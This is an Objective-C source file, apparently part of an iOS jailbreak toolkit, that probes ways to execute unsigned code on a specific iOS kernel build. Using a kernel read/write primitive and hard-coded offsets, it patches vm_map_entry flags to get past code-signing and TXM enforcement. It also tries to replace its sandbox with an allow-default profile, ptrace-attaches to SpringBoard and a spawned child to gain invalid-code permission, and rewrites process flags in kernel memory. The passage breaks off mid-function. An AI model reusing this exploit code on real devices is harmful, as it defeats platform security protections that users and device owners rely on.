#import "TCExecProbe.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCWatcher.h"
#import "TCVirtualFS.h"
#import "duo_milestone.h"
#import "krw.h"

#import <crt_externs.h>
#import <dispatch/dispatch.h>
#import <pthread.h>
#import "offsets_24a94425.h"
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach-o/dyld.h>
#import <mach-o/loader.h>
#import <mach/mach.h>
#import <mach/message.h>
#import <poll.h>
#import <signal.h>
#import <spawn.h>
#import <string.h>
#import <sys/wait.h>
#import <sys/mman.h>
#import <sys/sysctl.h>
#import <unistd.h>

/* When posix_spawn re-runs our own dev-signed executable with this argument,
 * park before UIKit/SwiftUI starts so it can serve as a ptrace target. */
__attribute__((constructor))
static void TCDummyChildTrap(void) {
    @autoreleasepool {
        for (NSString *arg in NSProcessInfo.processInfo.arguments) {
            if ([arg isEqualToString:@"--tc-dummy-child"]) {
                for (;;) sleep(1000);
            }
        }
    }
}

/* mach_vm_protect is a Mach trap stub exported by libsystem_kernel; the
 * SDK's mach/mach_vm.h is marked unsupported on iOS, so declare the ABI. */
extern int mach_vm_protect(uint32_t target_task, uint64_t address,
                           uint64_t size, int set_maximum,
                           int new_protection);
extern int ptrace(int request, int pid, void *addr, int data);
extern int csops(pid_t pid, unsigned int ops, void *useraddr,
                 size_t usersize);

#define EP_CS_OPS_ENTITLEMENTS_BLOB 7
#define EP_CS_OPS_DEBUGGED 0x10000000u
#define EP_P_LTRACED   0x00000400u
#define EP_P_LSIGEXC   0x00000800u
#define EP_P_LNOATTACH 0x00001000u
#define EP_P_LPPWAIT   0x00002000u

/*
 * xnu-13432 / 24A446 vm_map_entry layout (from the kernel type encodings and
 * the signed lara-f2 profile):
 *   +0x08 links.next (packed/PAC-signed 42-bit heap pointer)
 *   +0x10 vme_start
 *   +0x18 vme_end
 *   +0x38 vm_map_entry flags (u32), verified against 24A446 disassembly
 *   (vm_map_protect @ 0xfffffe000abceba0 and vm_map_entry_cs_associate):
 *          bits  4..6  protection
 *          bits  8..11 max_protection
 *          bit  19     0x00080000 csm_associated
 *          bit  21     0x00200000 vme_resilient_codesign (fault cs_bypass)
 *          bit  23     0x00800000 vme_xnu_user_debug
 *   vm_map header: +0x00 links.next (first entry), +0x28 nentries
 *
 * An anonymous page faulted through an entry with vme_xnu_user_debug set is
 * retyped XNU_USER_DEBUG by the pmap; SPTM allows RX permissions for that
 * frame type. Setting csm_associated makes vm_map_protect skip the TXM
 * debug-region association call. The page can then be made RX and executed.
 */
enum {
    EPEntryPrevOffset = 0x00,
    EPEntryNextOffset = 0x08,
    EPEntryStartOffset = 0x10,
    EPEntryEndOffset = 0x18,
    EPEntryFlagsOffset = 0x38,
    EPEntryScanBytes = 0x40,
    EPFlagProtShift = 4,
    EPFlagProtMask = 0x70,
    EPFlagMaxProtShift = 8,
    EPFlagMaxProtMask = 0xf00,
    EPFlagCSMAssociated = 0x00080000,
    EPFlagResilientCodesign = 0x00200000,
    EPFlagXNUUserDebug = 0x00800000,
    EPTaskMapOffset = 0x28,
    EPProcROOffset = 0x18,
    EPProcROTaskOffset = 0x08,
};

/* mov w0, #0x1337; ret */
static const uint8_t kEPPayload[] = {
    0xE0, 0x66, 0x82, 0x52, 0xC0, 0x03, 0x5F, 0xD6,
};

static NSError *EPError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:@"TweakCore.ExecProbe" code:code
                           userInfo:@{NSLocalizedDescriptionKey:
                               message ?: @"exec probe failed"}];
}

static uint64_t EPNormalizePointer(uint64_t raw) {
    if (!raw) return 0;
    /* 42-bit sign-extended form (covers the 0xfffffe... kernel map). */
    uint64_t c42 = raw & 0x3ffffffffffULL;
    if (c42 & 0x20000000000ULL) c42 |= ~0x3ffffffffffULL;
    if (c42 >= 0xffff800000000000ULL && c42 != ~0ULL) return c42;
    /* 47-bit kernel VA form: address bits 46:0, bit 55 selects TTBR1 and
     * bits 63:56 / 54:47 hold the PAC. Covers TXM objects (0xfffffd...). */
    uint64_t c47 = raw & 0x7fffffffffffULL;
    if (c47 & 0x400000000000ULL) c47 |= ~0x7fffffffffffULL;
    if (c47 >= 0xffff800000000000ULL && c47 != ~0ULL) return c47;
    uint64_t v = raw & 0x00ffffffffffffffULL;
    if (v & 0x0000800000000000ULL) v |= 0xff00000000000000ULL;
    if (v >= 0xfffff00000000000ULL && v != ~0ULL) return v;
    return c42;
}

static BOOL EPIsKernelPointer(uint64_t value) {
    return value >= 0xffff800000000000ULL && value != ~0ULL;
}

/* 24A446 copy_validate_kernel_addr accepts KVA
 * [0xfffffe0000000000, 0xfffffed000000000) and the physmap/TXM aperture
 * range [0xfffffd0000000000, 0xfffffe0000000000). Anything else panics in
 * copyio, so reject before issuing a KRW read. */
static BOOL EPIsValidKernelVA(uint64_t value) {
    if (value >= 0xfffffe0000000000ULL && value < 0xfffffed000000000ULL)
        return YES;
    if (value >= 0xfffffd0000000000ULL && value < 0xfffffe0000000000ULL)
        return YES;
    return NO;
}

static BOOL EPRead(TCKernel *kernel, uint64_t address, void *buffer,
                   size_t size) {
    if (!buffer || !size || !EPIsValidKernelVA(address) ||
        address > 0xffffffffffffffffULL - size)
        return NO;
    if ([kernel readAddress:address buffer:buffer size:size]) return YES;
    usleep(5000);
    return [kernel readAddress:address buffer:buffer size:size];
}

static uint64_t EPTaskForProc(TCKernel *kernel, uint64_t proc,
                              BOOL *fromProcROOut) {
    uint64_t procRO = 0, task = 0;
    if (EPRead(kernel, proc + EPProcROOffset, &procRO, sizeof(procRO))) {
        procRO = EPNormalizePointer(procRO);
        if (EPIsKernelPointer(procRO) &&
            EPRead(kernel, procRO + EPProcROTaskOffset, &task,
                   sizeof(task))) {
            task = EPNormalizePointer(task);
            if (EPIsKernelPointer(task)) {
                if (fromProcROOut) *fromProcROOut = YES;
                return task;
            }
        }
    }
    /* Fallback to proc->task offset used by the 24A446 iPad14,6 table. */
    if (EPRead(kernel, proc + 0x768, &task, sizeof(task))) {
        task = EPNormalizePointer(task);
        if (EPIsKernelPointer(task)) {
            if (fromProcROOut) *fromProcROOut = NO;
            return task;
        }
    }
    return 0;
}

static uint64_t EPMapForTask(TCKernel *kernel, uint64_t task) {
    uint64_t mapRaw = 0;
    if (!EPRead(kernel, task + EPTaskMapOffset, &mapRaw, sizeof(mapRaw)))
        return 0;
    uint64_t map = EPNormalizePointer(mapRaw);
    return EPIsValidKernelVA(map) ? map : 0;
}

static BOOL EPEntryFlags(TCKernel *kernel, uint64_t entry, uint32_t *flagsOut) {
    uint64_t flagsWord = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &flagsWord,
                sizeof(flagsWord)))
        return NO;
    if (flagsOut) *flagsOut = (uint32_t)(flagsWord & 0xffffffffULL);
    return YES;
}

static BOOL EPFindEntry(TCKernel *kernel, uint64_t map, uint64_t va,
                        uint64_t *entryOut, uint32_t *flagsOut,
                        uint32_t *scannedOut) {
    uint64_t starts[2] = {0, 0};
    if (!map || !EPIsValidKernelVA(map)) {
        if (scannedOut) *scannedOut = 0;
        return NO;
    }
    (void)EPRead(kernel, map + 0x00, &starts[0], sizeof(starts[0]));
    (void)EPRead(kernel, map + 0x08, &starts[1], sizeof(starts[1]));
    uint64_t n0 = EPNormalizePointer(starts[0]);
    uint64_t n1 = EPNormalizePointer(starts[1]);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP maphdr map=0x%llx h0=0x%llx(h=0x%llx) h1=0x%llx(h=0x%llx) "
        @"va=0x%llx",
        (unsigned long long)map, (unsigned long long)starts[0],
        (unsigned long long)n0, (unsigned long long)starts[1],
        (unsigned long long)n1, (unsigned long long)va]);
    uint32_t scanned = 0;
    uint64_t cand[2] = {n0, n1};
    /* Try both map header link words as entry-chain starts, walking in both
     * directions (24A446 vm_map_entry links: prev +0x00, next +0x08,
     * start +0x10, end +0x18, flags +0x38). Every pointer is validated
     * against the copyio KVA range before reading. */
    for (int s = 0; s < 2; ++s) {
        for (int dir = 0; dir < 2; ++dir) {
            uint64_t entry = cand[s];
            if (!EPIsValidKernelVA(entry) || entry == map || (entry & 7))
                continue;
            unsigned logged = 0;
            for (uint32_t i = 0; i < 4096 && EPIsValidKernelVA(entry); ++i) {
                uint8_t raw[0x20];
                if (!EPRead(kernel, entry, raw, sizeof(raw))) break;
                uint64_t prevRaw = 0, nextRaw = 0, start = 0, end = 0;
                memcpy(&prevRaw, raw + EPEntryPrevOffset, sizeof(prevRaw));
                memcpy(&nextRaw, raw + EPEntryNextOffset, sizeof(nextRaw));
                memcpy(&start, raw + EPEntryStartOffset, sizeof(start));
                memcpy(&end, raw + EPEntryEndOffset, sizeof(end));
                scanned++;
                if (logged < 2) {
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"EPREMAP scan s=%d dir=%d i=%u entry=0x%llx "
                        @"start=0x%llx end=0x%llx prevRaw=0x%llx "
                        @"nextRaw=0x%llx",
                        s, dir, i, (unsigned long long)entry,
                        (unsigned long long)start, (unsigned long long)end,
                        (unsigned long long)prevRaw,
                        (unsigned long long)nextRaw]);
                    logged++;
                }
                if (start < end && end <= 0x100000000000ULL &&
                    va >= start && va < end) {
                    if (flagsOut)
                        (void)EPEntryFlags(kernel, entry, flagsOut);
                    if (entryOut) *entryOut = entry;
                    if (scannedOut) *scannedOut = scanned;
                    return YES;
                }
                if (start >= end || end > 0x100000000000ULL) break;
                uint64_t linkRaw = (dir == 0) ? nextRaw : prevRaw;
                uint64_t link = EPNormalizePointer(linkRaw);
                if (!EPIsValidKernelVA(link) || link == entry ||
                    link == map || (link & 7) != 0)
                    break;
                entry = link;
            }
        }
    }
    if (scannedOut) *scannedOut = scanned;
    return NO;
}

static BOOL EPPatchEntryFlags(TCKernel *kernel, uint64_t entry,
                              uint32_t *oldFlagsOut, uint32_t *newFlagsOut) {
    uint64_t oldWord = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &oldWord,
                sizeof(oldWord)))
        return NO;
    uint32_t oldFlags = (uint32_t)(oldWord & 0xffffffffULL);
    uint32_t newFlags = oldFlags;
    newFlags = (newFlags & ~(uint32_t)EPFlagMaxProtMask) |
        (7u << EPFlagMaxProtShift);          /* max_prot = R|W|X */
    newFlags |= EPFlagCSMAssociated;          /* skip TXM in vm_map_protect */
    newFlags |= EPFlagResilientCodesign;      /* fault_info.cs_bypass = true */
    newFlags |= EPFlagXNUUserDebug;           /* XNU_USER_DEBUG frame type */
    uint64_t newWord = (oldWord & 0xffffffff00000000ULL) |
        (uint64_t)newFlags;
    if (oldFlagsOut) *oldFlagsOut = oldFlags;
    if (newFlagsOut) *newFlagsOut = newFlags;
    if (newWord == oldWord) return YES;
    BOOL ok = NO;
    if (newWord > oldWord) {
        ok = [kernel kmax64:entry + EPEntryFlagsOffset value:newWord];
    } else {
        ok = [kernel write64:entry + EPEntryFlagsOffset value:newWord
                    observed:NO];
    }
    if (!ok) return NO;
    uint64_t verify = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &verify, sizeof(verify)))
        return NO;
    return verify == newWord;
}

static NSString *EPDescribeFlags(uint32_t flags) {
    return [NSString stringWithFormat:
        @"flags=0x%08x prot=%u maxprot=%u csm=%u rcs=%u debug=%u",
        flags,
        (unsigned)((flags & EPFlagProtMask) >> EPFlagProtShift),
        (unsigned)((flags & EPFlagMaxProtMask) >> EPFlagMaxProtShift),
        (unsigned)((flags & EPFlagCSMAssociated) != 0),
        (unsigned)((flags & EPFlagResilientCodesign) != 0),
        (unsigned)((flags & EPFlagXNUUserDebug) != 0)];
}

static void EPDumpCredLabel(TCKernel *kernel, uint64_t proc, const char *who,
                            int amfiSlot, int sbSlot) {
    uint64_t procRO = 0, cred = 0, crRaw = 0, crLabel = 0;
    if (!proc || !EPRead(kernel, proc + 0x18, &procRO, 8)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG label %s proc=0x%llx ro-read-fail", who,
            (unsigned long long)proc]);
        return;
    }
    procRO = EPNormalizePointer(procRO);
    if (!EPIsKernelPointer(procRO) ||
        !EPRead(kernel, procRO + 0x30, &cred, 8)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG label %s ro=0x%llx cred-read-fail", who,
            (unsigned long long)procRO]);
        return;
    }
    cred = EPNormalizePointer(cred);
    if (!EPIsKernelPointer(cred) ||
        !EPRead(kernel, cred + 0x78, &crRaw, 8)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG label %s cred=0x%llx crlabel-read-fail", who,
            (unsigned long long)cred]);
        return;
    }
    crLabel = EPNormalizePointer(crRaw);
    uint64_t owner = 0, slots[4] = {0};
    if (EPIsKernelPointer(crLabel)) {
        (void)EPRead(kernel, crLabel, &owner, 8);
        (void)EPRead(kernel, crLabel + 8, slots, sizeof(slots));
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPDIAG label %s proc=0x%llx ro=0x%llx cred=0x%llx crRaw=0x%llx crLabel=0x%llx owner=0x%llx slots=%llx,%llx,%llx,%llx amfiSlot=%d sbSlot=%d",
        who, (unsigned long long)proc, (unsigned long long)procRO,
        (unsigned long long)cred, (unsigned long long)crRaw,
        (unsigned long long)crLabel, (unsigned long long)owner,
        (unsigned long long)slots[0], (unsigned long long)slots[1],
        (unsigned long long)slots[2], (unsigned long long)slots[3],
        amfiSlot, sbSlot]);
    if (amfiSlot >= 0 && amfiSlot < 4 && slots[amfiSlot]) {
        uint64_t ent = EPNormalizePointer(slots[amfiSlot]);
        uint64_t ew[8] = {0};
        BOOL ok = EPIsKernelPointer(ent) &&
            EPRead(kernel, ent, ew, sizeof(ew));
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG label %s amfiEnt raw=0x%llx norm=0x%llx ok=%d q=%llx,%llx,%llx,%llx",
            who, (unsigned long long)slots[amfiSlot],
            (unsigned long long)ent, ok,
            (unsigned long long)ew[0], (unsigned long long)ew[1],
            (unsigned long long)ew[2], (unsigned long long)ew[3]]);
    }
    if (sbSlot >= 0 && sbSlot < 4 && slots[sbSlot]) {
        uint64_t sb = EPNormalizePointer(slots[sbSlot]);
        uint64_t sw[12] = {0};
        BOOL ok = EPIsKernelPointer(sb) &&
            EPRead(kernel, sb, sw, sizeof(sw));
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG label %s sb raw=0x%llx norm=0x%llx ok=%d q=%llx,%llx,%llx,%llx,%llx,%llx,%llx,%llx",
            who, (unsigned long long)slots[sbSlot],
            (unsigned long long)sb, ok,
            (unsigned long long)sw[0], (unsigned long long)sw[1],
            (unsigned long long)sw[2], (unsigned long long)sw[3],
            (unsigned long long)sw[4], (unsigned long long)sw[5],
            (unsigned long long)sw[6], (unsigned long long)sw[7]]);
    }
}

static BOOL EPMemContains(const uint8_t *buf, size_t len,
                          const char *needle) {
    size_t n = strlen(needle);
    if (n == 0 || len < n) return NO;
    for (size_t i = 0; i + n <= len; ++i) {
        if (buf[i] == (uint8_t)needle[0] && memcmp(buf + i, needle, n) == 0)
            return YES;
    }
    return NO;
}

typedef struct {
    BOOL ok;
    uint32_t magic;
    uint32_t size;
    uint32_t bufx;
    uint32_t bufr;
    uint64_t bufPtr;
} EPMsgbuf;

/* msgbufp sits at kernel __DATA 0xfffffe000b646748 on 24A446; read the
 * ring header and buffer pointer. */
static EPMsgbuf EPMsgbufSnapshot(TCKernel *kernel) {
    EPMsgbuf s = {0};
    uint64_t global = 0xfffffe000b646748ULL + kernel.kernelSlide;
    uint64_t raw = 0;
    if (!EPRead(kernel, global, &raw, 8)) return s;
    uint64_t ptr = EPNormalizePointer(raw);
    uint32_t hdr[4] = {0};
    uint64_t braw = 0;
    if (!EPIsKernelPointer(ptr) ||
        !EPRead(kernel, ptr, hdr, 16) ||
        !EPRead(kernel, ptr + 16, &braw, 8)) {
        return s;
    }
    s.ok = YES;
    s.magic = hdr[0];
    s.size = hdr[1];
    s.bufx = hdr[2];
    s.bufr = hdr[3];
    s.bufPtr = EPNormalizePointer(braw);
    return s;
}

/* Read bytes [start, start+len) out of the wrapping msgbuf ring. */
static BOOL EPMsgbufReadRing(TCKernel *kernel, const EPMsgbuf *s,
                             uint32_t start, uint32_t len,
                             uint8_t *out) {
    if (!s->ok || s->magic != 0x063061 || s->size == 0 ||
        start >= s->size || len > s->size ||
        !EPIsKernelPointer(s->bufPtr)) {
        return NO;
    }
    uint32_t part1 = s->size - start;
    if (part1 > len) part1 = len;
    if (!EPRead(kernel, s->bufPtr + start, out, part1)) return NO;
    if (part1 < len &&
        !EPRead(kernel, s->bufPtr, out + part1, len - part1)) {
        return NO;
    }
    return YES;
}

/* Log whatever the kernel appended to msgbuf since the pre snapshot. */
static void EPLogMsgbufDelta(TCKernel *kernel, EPMsgbuf pre, NSString *tag) {
    EPMsgbuf post = EPMsgbufSnapshot(kernel);
    uint32_t delta = 0;
    if (pre.ok && post.ok && pre.size == post.size && pre.size > 0) {
        delta = (post.bufx + post.size - pre.bufx) % post.size;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPATTACH %@ msgbuf preOk=%d x=%u postOk=%d x=%u size=%u delta=%u",
        tag, pre.ok, pre.bufx, post.ok, post.bufx, post.size, delta]);
    if (delta == 0 || delta > post.size) return;
    uint32_t want = delta > 8192 ? 8192 : delta;
    uint32_t start = (post.bufx + post.size - want) % post.size;
    uint8_t *chunk = (uint8_t *)malloc(want);
    if (!chunk) return;
    if (EPMsgbufReadRing(kernel, &post, start, want, chunk)) {
        BOOL sawAMFI = EPMemContains(chunk, want, "AMFI:");
        BOOL sawTFP = EPMemContains(chunk, want, "task_for_pid");
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPATTACH %@ delta start=%u want=%u sawAMFI=%d sawTFP=%d",
            tag, start, want, sawAMFI, sawTFP]);
        NSMutableString *text = [NSMutableString string];
        for (uint32_t k = 0; k < want; ++k) {
            unsigned char c = chunk[k];
            if (c == '\n') c = '|';
            else if (c == '\r' || c == '\t') c = ' ';
            if (c >= 32 && c < 127) [text appendFormat:@"%c", c];
            else [text appendString:@"."];
        }
        for (NSUInteger pos = 0; pos < text.length; pos += 700) {
            NSUInteger len = MIN((NSUInteger)700, text.length - pos);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPATTACH %@ text[%lu+%lu]: %@", tag,
                (unsigned long)pos, (unsigned long)len,
                [text substringWithRange:NSMakeRange(pos, len)]]);
        }
    } else {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPATTACH %@ delta read failed", tag]);
    }
    free(chunk);
}

/* Try ptrace(PT_ATTACHEXC) directly from Hvrizxn (tracing cred = our own app
 * container) against a freshly posix_spawn'd copy of our dev-signed binary
 * (same uid, get-task-allow inherited from our signature). Success calls
 * cs_allow_invalid() on both child and us, setting our TXM allowsInvalidCode. */
static BOOL EPDirectAttachProbe(TCKernel *kernel, TCProcessInfo *selfInfo) {
    char exe[PATH_MAX] = {0};
    uint32_t exeSize = sizeof(exe);
    int pathRet = _NSGetExecutablePath(exe, &exeSize);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPATTACH exe ret=%d path=%s", pathRet, exe]);

    {
        typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
        sandbox_check_fn sc = (sandbox_check_fn)dlsym(RTLD_DEFAULT,
                                                      "sandbox_check");
        errno = 0;
        int sd = sc ? sc(getpid(), "system-debug", 0) : -99;
        int sdErr = errno;
        errno = 0;
        int pe = sc ? sc(getpid(), "process-exec", 1, exe) : -99;
        int peErr = errno;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPATTACH sandbox_check fn=%d system-debug=%d errno=%d process-exec=%d errno=%d",
            sc != NULL, sd, sdErr, pe, peErr]);
    }

    {
        TCProcessInfo *fp = [TCProcess.shared processNamed:@"fairplayd.A2"];
        if (fp) {
            errno = 0;
            int kr = kill(fp.pid, 0);
            int ke = errno;
            errno = 0;
            int selfK = kill(getpid(), 0);
            int selfE = errno;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPATTACH kill probe fairplayd=%d errno=%d self=%d errno=%d",
                kr, ke, selfK, selfE]);
        }
    }

    {
        /* Try replacing our own sandbox with an allow-default profile via the
         * libsystem_sandbox API. If the kernel permits it, process-fork/exec
         * and system-debug become allowed for this app. */
        typedef int (*sandbox_init_fn)(const char *, uint64_t, char **);
        sandbox_init_fn si = (sandbox_init_fn)dlsym(RTLD_DEFAULT,
                                                    "sandbox_init");
        char *sbErr = NULL;
        errno = 0;
        int ir = si ? si("(version 1)(allow default)", 0, &sbErr) : -99;
        int ierr = errno;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPATTACH self sandbox_init fn=%d ret=%d errno=%d err=%s",
            si != NULL, ir, ierr, sbErr ? sbErr : "none"]);
        if (si) {
            typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
            sandbox_check_fn sc2 = (sandbox_check_fn)dlsym(RTLD_DEFAULT,
                                                           "sandbox_check");
            if (sc2) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPATTACH self after sandbox_init system-debug=%d process-fork=%d",
                    sc2(getpid(), "system-debug", 0),
                    sc2(getpid(), "process-fork", 0)]);
            }
        }
    }

    EPMsgbuf fkPre = EPMsgbufSnapshot(kernel);
    errno = 0;
    pid_t fk = fork();
    int fkErr = errno;
    if (fk == 0) _exit(0);
    if (fk > 0) {
        int st = 0;
        waitpid(fk, &st, 0);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPATTACH fork ret=%d errno=%d", (int)fk, fkErr]);
    EPLogMsgbufDelta(kernel, fkPre, @"fork");

    EPMsgbuf spPre = EPMsgbufSnapshot(kernel);
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    posix_spawnattr_setflags(&attr, 0);
    char *spawnArgs[3] = { exe, (char *)"--tc-dummy-child", NULL };
    pid_t child = 0;
    errno = 0;
    int sr = posix_spawn(&child, exe, NULL, &attr, spawnArgs,
                         *_NSGetEnviron());
    int sErr = errno;
    posix_spawnattr_destroy(&attr);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPATTACH spawn ret=%d errno=%d child=%d", sr, sErr,
        (int)child]);
    EPLogMsgbufDelta(kernel, spPre, @"spawn");

    uint64_t txm = 0, allows = 0;
    if (selfInfo.procAddress) {
        BOOL fromRO = NO;
        uint64_t task = EPTaskForProc(kernel, selfInfo.procAddress, &fromRO);
        uint64_t map = task ? EPMapForTask(kernel, task) : 0;
        uint64_t pmapRaw = 0, pmap = 0, txmRaw = 0;
        if (map) (void)EPRead(kernel, map + 0x58, &pmapRaw, 8);
        pmap = EPNormalizePointer(pmapRaw);
        if (EPIsKernelPointer(pmap))
            (void)EPRead(kernel, pmap + 0x88, &txmRaw, 8);
        txm = EPNormalizePointer(txmRaw);
        if (txm >= 0xffff800000000000ULL && txm != ~0ULL)
            (void)EPRead(kernel, txm + 0x30, &allows, 8);
    }
    if (sr != 0 || child <= 0) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPATTACH spawn failed; trying SpringBoard as ptrace target; self txm=0x%llx allows=0x%llx",
            (unsigned long long)txm, (unsigned long long)allows]);
        TCProcessInfo *sbInfo =
            [TCProcess.shared processNamed:@"SpringBoard"];
        if (sbInfo.procAddress && sbInfo.pid > 1) {
            uint32_t sflag = [kernel read32OrZero:sbInfo.procAddress + 0x444];
            uint32_t slf = [kernel read32OrZero:sbInfo.procAddress + 0x448];
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPATTACH target SpringBoard pid=%d proc=0x%llx pflag=0x%x lflag=0x%x",
                (int)sbInfo.pid, (unsigned long long)sbInfo.procAddress,
                sflag, slf]);
            EPMsgbuf sbPre = EPMsgbufSnapshot(kernel);
            errno = 0;
            int ar2 = ptrace(14 /* PT_ATTACHEXC */, sbInfo.pid, NULL, 0);
            int aErr2 = errno;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPATTACH ptrace(PT_ATTACHEXC, SpringBoard %d) ret=%d errno=%d",
                (int)sbInfo.pid, ar2, aErr2]);
            EPLogMsgbufDelta(kernel, sbPre, @"self->SpringBoard");
            allows = 0;
            if (txm >= 0xffff800000000000ULL && txm != ~0ULL)
                (void)EPRead(kernel, txm + 0x30, &allows, 8);
            if (selfInfo.procAddress) {
                uint32_t lf = [kernel read32OrZero:
                    selfInfo.procAddress + 0x448];
                uint32_t slf2 = [kernel read32OrZero:
                    sbInfo.procAddress + 0x448];
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPATTACH after SB attach self lflag=0x%x SB lflag=0x%x self txm=0x%llx allows=0x%llx bit0=%llu",
                    lf, slf2, (unsigned long long)txm,
                    (unsigned long long)allows,
                    (unsigned long long)(allows & 1)]);
            }
            if (ar2 == 0) {
                int detachRet = -1, detachErr = 0;
                for (int i = 0; i < 60; ++i) {
                    errno = 0;
                    detachRet = ptrace(11 /* PT_DETACH */, sbInfo.pid,
                                       (void *)1, 0);
                    detachErr = errno;
                    if (detachRet == 0) {
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"EPATTACH SpringBoard detach ok attempt=%d", i]);
                        break;
                    }
                    usleep(25000);
                }
                if (detachRet != 0) {
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"EPATTACH SpringBoard detach FAILED ret=%d errno=%d; clearing flags via KRW",
                        detachRet, detachErr]);
                    uint32_t restored = slf & ~(0x400u | 0x800u | 0x2000u);
                    (void)[kernel writeBuffer:sbInfo.procAddress + 0x448
                                        input:&restored size:4];
                }
                uint32_t slfAfter = [kernel read32OrZero:
                    sbInfo.procAddress + 0x448];
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPATTACH SpringBoard lflag after=0x%x", slfAfter]);
            }
        }
        return (allows & 1) != 0;
    }

    usleep(400000);
    TCProcessInfo *childInfo = [TCProcess.shared processForPID:child];
    uint32_t cflag = 0, clflag = 0;
    if (childInfo.procAddress) {
        cflag = [kernel read32OrZero:childInfo.procAddress + 0x444];
        clflag = [kernel read32OrZero:childInfo.procAddress + 0x448];
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPATTACH child proc=0x%llx alive=%d pflag=0x%x lflag=0x%x",
        (unsigned long long)(childInfo.procAddress ?: 0),
        childInfo != nil, cflag, clflag]);

    EPMsgbuf pre = EPMsgbufSnapshot(kernel);
    errno = 0;
    int ar = ptrace(14 /* PT_ATTACHEXC */, child, NULL, 0);
    int aErr = errno;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPATTACH ptrace(PT_ATTACHEXC, %d) ret=%d errno=%d",
        (int)child, ar, aErr]);
    EPLogMsgbufDelta(kernel, pre, @"self->child");

    allows = 0;
    if (txm >= 0xffff800000000000ULL && txm != ~0ULL)
        (void)EPRead(kernel, txm + 0x30, &allows, 8);
    if (selfInfo.procAddress) {
        uint32_t lf = [kernel read32OrZero:selfInfo.procAddress + 0x448];
        uint32_t cf2 = childInfo.procAddress ?
            [kernel read32OrZero:childInfo.procAddress + 0x448] : 0;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPATTACH after attach self lflag=0x%x child lflag=0x%x self txm=0x%llx allows=0x%llx bit0=%llu",
            lf, cf2, (unsigned long long)txm,
            (unsigned long long)allows,
            (unsigned long long)(allows & 1)]);
    }
    if (ar == 0) {
        int detachRet = -1, detachErr = 0;
        for (int i = 0; i < 20; ++i) {
            errno = 0;
            detachRet = ptrace(11 /* PT_DETACH */, child, (void *)1, 0);
            detachErr = errno;
            if (detachRet == 0) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPATTACH detach ok attempt=%d", i]);
                break;
            }
            usleep(50000);
        }
        if (detachRet != 0) {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPATTACH detach failed ret=%d errno=%d", detachRet,
                detachErr]);
        }
    }
    errno = 0;
    int kr = kill(child, SIGKILL);
    int kErr = errno;
    int st = 0;
    waitpid(child, &st, 0);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPATTACH child cleanup kill=%d errno=%d status=0x%x",
        kr, kErr, st]);
    return (allows & 1) != 0;
}

/* Discover p_lflag by calling ptrace(PT_DENY_ATTACH), which sets exactly
 * P_LNOATTACH (0x1000) in p_lflag on this release kernel, then clear that bit
 * back and set P_LPPWAIT (0x2000). While P_LPPWAIT is set, issignal_locked()
 * filters stopsigmask out of the pending set and skips the P_LTRACED debugger
 * exception path, so a PT_ATTACHEXC SIGSTOP queued on us is never delivered. */
static int EPDiscoverProcLFlag(TCKernel *kernel, uint64_t proc) {
    enum { kBase = 0x100, kLen = 0x500 };
    uint8_t before[kLen], after[kLen];
    if (!EPRead(kernel, proc + kBase, before, sizeof(before))) {
        TCTweakCoreWatcherLog(@"EPDIAG lflag before-read failed");
        return -1;
    }
    errno = 0;
    int denyRet = ptrace(31 /* PT_DENY_ATTACH */, 0, NULL, 0);
    int denyErrno = errno;
    usleep(20000);
    if (!EPRead(kernel, proc + kBase, after, sizeof(after))) {
        TCTweakCoreWatcherLog(@"EPDIAG lflag after-read failed");
        return -1;
    }
    int found = -1;
    for (int off = 0; off + 4 <= kLen; off += 4) {
        uint32_t b = 0, a = 0;
        memcpy(&b, before + off, 4);
        memcpy(&a, after + off, 4);
        if (a == b) continue;
        if ((a & EP_P_LNOATTACH) && !(b & EP_P_LNOATTACH) &&
            (a & ~EP_P_LNOATTACH) == (b & ~EP_P_LNOATTACH)) {
            if (found >= 0) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
